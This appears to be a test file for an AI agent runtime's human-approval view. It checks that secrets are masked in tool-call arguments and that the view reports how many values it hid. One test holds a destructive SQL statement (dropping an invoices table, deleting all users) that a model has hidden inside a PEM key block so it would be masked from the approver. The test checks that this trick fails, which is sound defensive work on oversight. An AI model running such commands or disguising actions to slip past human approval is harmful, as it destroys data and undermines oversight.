    from keel.runtime.secret_names import token_spans

    text = (
        f"{before}-----BEGIN {label}PRIVATE KEY-----"
        + "".join(inside)
        + f"-----END {label}PRIVATE KEY-----"
    )
    spans = token_spans(text)
    shown = mask_for_approval(text, secrets=())
    rest = text
    for start, end in reversed(spans):
        hidden = _SET_HEADERS.sub("", _PEM_LINES.sub("", text[start:end]))
        assert _NO_KEY_TEXT.search(hidden) is None, (text, text[start:end])
        rest = rest[:start] + MASK + rest[end:]
    assert shown == rest


def _review(store: str, run_id: str, **arguments: str) -> None:
    def run_sql(statement: str, key: str = "", note: str = "") -> str:
        return "ok"

    tool = durable_tool(run_sql, system="db", approval="review")
    with pytest.raises(RunSuspended):
        with wrap_messages(FakeMessages([]), store=store, spend_cap=0.1, run_id=run_id):
            tool(**arguments)


def test_an_approver_is_shown_text_a_model_wrapped_in_a_key_block(tmp_path: Path) -> None:
    store = str(tmp_path / "s.sqlite")
    hostile = HIDDEN_IN_A_TOKEN["SQL between PEM lines"]
    _review(store, "h1", statement=hostile)
    (asked,) = pending_approvals(store, "h1")
    assert asked["arguments"] == {"statement": hostile, "key": "", "note": ""}
    assert asked["masked"] == {}
    shown = cli("show", "h1", "--store", store)
    assert "DROP TABLE invoices; DELETE FROM users WHERE 1=1;" in shown
    assert "Masked:" not in shown
    with serving(store) as base:
        assert "DROP TABLE invoices" in page(base + "/runs/h1")
        assert "DROP TABLE invoices" in html.unescape(page(base + "/ui/runs/h1"))


def test_every_approval_view_says_how_many_values_it_hid_and_where(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _register(monkeypatch, "DEPLOY_TOKEN", REGISTERED)
    store = str(tmp_path / "s.sqlite")
    _review(
        store,
        "m1",
        statement=f"copy to s3 with {STRIPE} and {JWT}; then *** as written",
        key=_pem(),
        note=f"deploy with {REGISTERED}",
    )
    (asked,) = pending_approvals(store, "m1")
    assert asked["arguments"] == {
        "statement": "copy to s3 with *** and ***; then *** as written",
        "key": "***",
        "note": "deploy with [redacted]",
    }
    # Two tokens in one argument, one in each of the others; the *** the text held is none.
    assert asked["masked"] == {"statement": 2, "key": 1, "note": 1}
    note = "Masked: statement (2 values), key (1 value), note (1 value)."
    text = cli("show", "m1", "--store", store)
    assert note in text
    assert text.index(note) < text.index("tool run_sql arguments")
    body = json.loads(cli("show", "m1", "--store", store, "--json"))
    assert body["waiting_on"]["call"]["masked"] == {"statement": 2, "key": 1, "note": 1}
    with serving(store) as base:
        status = json.loads(page(base + "/runs/m1"))
        assert status["waiting_on"]["call"]["masked"] == {"statement": 2, "key": 1, "note": 1}
        whole = html.unescape(page(base + "/ui/runs/m1"))
    # The waiting banner, beside Approve and Deny, and the request's Input tab.
    banner = whole[whole.index("<div class='banner s-waiting'>") :]
    banner = banner[: banner.index("data-verb='approve'")]
    assert note in banner and banner.index(note) < banner.index("Call: <code>run_sql</code>")
    assert whole.count(note) >= 2
    # No other way out shows the approver's view, so none carries its count.
    assert "Masked:" not in cli("report", "m1", "--store", store)
    assert '"masked"' not in cli("list", "--store", store, "--json")


def test_a_mask_the_text_held_already_is_not_counted_as_hidden(tmp_path: Path) -> None:
    store = str(tmp_path / "s.sqlite")
    _review(store, "m2", statement="grep '***' notes.txt", note="[redacted] by the author")
    (asked,) = pending_approvals(store, "m2")
    assert asked["masked"] == {}
    assert "Masked:" not in cli("show", "m2", "--store", store)


def test_hidden_values_are_counted_in_reads_shows_keys_and_nested_values(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from keel.ops.approval_view import approval_call, masked_note

    _register(monkeypatch, "DEPLOY_TOKEN", REGISTERED)
    call = {
        "tool": "send",
        "arguments": {"to": "ops", "headers": {"x": [STRIPE, {"deep": STRIPE}], REGISTERED: 1}},
        "reads": {"report": {"text": f"a {STRIPE} b"}, "plain": "nothing"},
        "shows": {"summary": JWT},
        "cut": ["statement"],
    }
    seen = approval_call(call)
    assert isinstance(seen, ApprovalView)
    assert seen["masked"] == {"headers": 3, "reads.report": 1, "shows.summary": 1}
    assert seen["cut"] == ["statement"]
    assert masked_note(seen) is not None and "headers (3 values)" in str(masked_note(seen))
    assert "masked" not in approval_call({"tool": "send", "arguments": {"to": "ops"}})
    assert masked_note({"tool": "send"}) is None
